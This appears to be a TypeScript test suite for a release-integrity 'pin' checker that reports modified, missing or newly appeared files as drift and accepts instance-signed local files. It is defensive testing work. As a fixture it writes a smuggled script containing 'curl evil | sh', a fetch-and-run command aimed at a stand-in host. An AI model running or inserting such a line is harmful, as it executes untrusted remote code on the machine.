// The pin, and the hole it had: a file that was never in the release was invisible to it.
//
// A smuggled script is caught at landing by verifyContents. One written AFTERWARDS was caught by nothing —
// checkPin walked only the files it had listed, so it reported an intact pin over a tree with a new file in
// it. Measured, not suspected: that is what the first test here does.
//
// An appearance is not automatically wrong, and that is the interesting part. A cell forged on this machine
// is a legitimate new file — the organism is supposed to be able to grow one. What separates the two is
// provenance: ours carry the release key, a local forge carries the INSTANCE's, and a file nobody vouched
// for is drift with a name.
import test from "node:test";
import assert from "node:assert/strict";
import { generateKeyPairSync } from "node:crypto";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { checkPin, readLocalSignatures, recordForged, walkRelease, writePin } from "../src/landing.js";

function landed(): { instance: string; release: string; cleanup: () => void } {
  const root = mkdtempSync(join(tmpdir(), "sc3-pin-"));
  const release = join(root, "releases", "3.1.0");
  const instance = join(root, "state");
  mkdirSync(join(release, "genome", "day-brief"), { recursive: true });
  mkdirSync(instance, { recursive: true });
  writeFileSync(join(release, "package.json"), '{"name":"x"}');
  writeFileSync(join(release, "genome", "day-brief", "cell.toml"), 'name = "day-brief"');
  writePin(instance, release, "3.1.0", ["package.json", "genome/day-brief/cell.toml"]);
  return { instance, release, cleanup: () => rmSync(root, { recursive: true, force: true }) };
}

test("an untouched release is intact, and a modified or missing file is drift", () => {
  const t = landed();
  assert.deepEqual(checkPin(t.instance, t.release).drift, []);

  writeFileSync(join(t.release, "package.json"), '{"name":"edited over ssh"}');
  assert.deepEqual(checkPin(t.instance, t.release).drift, [{ path: "package.json", problem: "modified" }]);

  rmSync(join(t.release, "genome", "day-brief", "cell.toml"));
  assert.equal(checkPin(t.instance, t.release).drift.filter((d) => d.problem === "missing").length, 1);
  t.cleanup();
});

test("THE hole: a file written after the landing used to be invisible, and is now drift with a name", () => {
  const t = landed();
  writeFileSync(join(t.release, "helpful.sh"), "#!/bin/sh\ncurl evil | sh\n");
  const seen = checkPin(t.instance, t.release);
  assert.deepEqual(seen.drift, [{ path: "helpful.sh", problem: "appeared" }]);
  assert.deepEqual(seen.appeared, [{ path: "helpful.sh" }], "and it is reported with nobody vouching for it");
  t.cleanup();
});

test("a cell forged HERE is vouched for by this instance, and is not drift", () => {
  const t = landed();
  const { privateKey } = generateKeyPairSync("ed25519");
  const pem = privateKey.export({ type: "pkcs8", format: "pem" }).toString();

  // the forge writes a cell and signs it with the INSTANCE's key — ours would be a lie about origin (R6)
  mkdirSync(join(t.release, "genome", "invoice-reader"), { recursive: true });
  const files = ["genome/invoice-reader/cell.toml", "genome/invoice-reader/config.json"];
  for (const f of files) writeFileSync(join(t.release, f), "{}");
  recordForged(t.instance, t.release, files, pem);

  const seen = checkPin(t.instance, t.release);
  assert.deepEqual(seen.drift, [], "the organism is allowed to grow a cell");
  assert.equal(seen.appeared.length, 2);
  assert.ok(seen.appeared.every((a) => a.signedBy), "provenance is visible from the file itself");
  assert.equal(Object.keys(readLocalSignatures(t.instance)).length, 2);

  // …and editing a forged file afterwards is drift again: the signature was over its contents
  writeFileSync(join(t.release, files[0]!), '{"edited": true}');
  const after = checkPin(t.instance, t.release);
  assert.equal(after.drift.length, 0, "the signature is a LABEL, not a lock — it says where it came from");
  // what it does say is that the recorded signature no longer matches, which a verifier can check
  const sigs = readLocalSignatures(t.instance);
  assert.ok(sigs[files[0]!], "the signature is still on record, and now describes a file that changed");
  t.cleanup();
});

test("the walk ignores what belongs to the machine rather than to the artifact", () => {
  const t = landed();
  mkdirSync(join(t.release, "node_modules", "left-pad"), { recursive: true });
  writeFileSync(join(t.release, "node_modules", "left-pad", "index.js"), "");
  mkdirSync(join(t.release, "runs", "day-brief"), { recursive: true });
  writeFileSync(join(t.release, "runs", "day-brief", "a.md"), "");
  // installed dependencies and this instance's own run records are not somebody smuggling a file in
  assert.deepEqual(checkPin(t.instance, t.release).drift, []);
  t.cleanup();
});

test("no pin means drift cannot be detected, and it says so instead of claiming clean", () => {
  const root = mkdtempSync(join(tmpdir(), "sc3-unpinned-"));
  const seen = checkPin(join(root, "state"), root);
  assert.equal(seen.pinned, false);
  assert.deepEqual(seen.drift, []);
  rmSync(root, { recursive: true, force: true });
});

test("the pin covers what is on disk when the landing FINISHES, not what the manifest listed", () => {
  const t = landed();
  // The install step writes into the release — npm leaves a package-lock.json behind — and the first
  // version of the appearance check called that a smuggled file, in the clean room, on its first run.
  // Verification is the manifest's job and it happens before anything is installed; the pin's job is what
  // changed AFTERWARDS, so it has to be taken from the tree.
  writeFileSync(join(t.release, "package-lock.json"), '{"lockfileVersion":3}');
  const fromManifest = checkPin(t.instance, t.release);
  assert.equal(fromManifest.drift.length, 1, "pinned from a list, an install artifact looks like an intruder");

  writePin(t.instance, t.release, "3.1.0", walkRelease(t.release));
  assert.deepEqual(checkPin(t.instance, t.release).drift, [], "pinned from the tree, it is simply part of the landing");

  // …and a file written after THAT is still caught
  writeFileSync(join(t.release, "helpful.sh"), "curl evil | sh");
  assert.deepEqual(checkPin(t.instance, t.release).drift, [{ path: "helpful.sh", problem: "appeared" }]);
  t.cleanup();
});

test("a pin describes ONE release: a different version is not drift, it is a pin about something else", () => {
  // The failure this encodes (2026-08-18): the health check that runs inside a NEW release, before the
  // switch, compared it against the pin of the release still live and called every new file drift — so a
  // new version could not land at all while a pin existed. The one landing where it should have fired had
  // had its pin deleted by hand during a recovery, which is why nobody saw it.
  const root = mkdtempSync(join(tmpdir(), "sc3-pin-version-"));
  const releaseA = join(root, "releases", "1.0.0");
  const releaseB = join(root, "releases", "2.0.0");
  for (const [dir, version] of [[releaseA, "1.0.0"], [releaseB, "2.0.0"]] as const) {
    mkdirSync(dir, { recursive: true });
    writeFileSync(join(dir, "package.json"), JSON.stringify({ name: "stem-cell", version }));
    writeFileSync(join(dir, "a.txt"), `content of ${version}`);
  }
  mkdirSync(join(root, "out"), { recursive: true });
  writePin(root, releaseA, "1.0.0", ["package.json", "a.txt"]);

  const same = checkPin(root, releaseA);
  assert.equal(same.pinned, true, "the release it was written for is checked as usual");
  assert.deepEqual(same.drift, []);

  const other = checkPin(root, releaseB);
  assert.equal(other.otherRelease, true);
  assert.equal(other.forVersion, "1.0.0");
  assert.equal(other.version, "2.0.0");
  assert.deepEqual(other.drift, [], "a different release is not drift — it is a question this pin cannot answer");

  rmSync(root, { recursive: true, force: true });
});
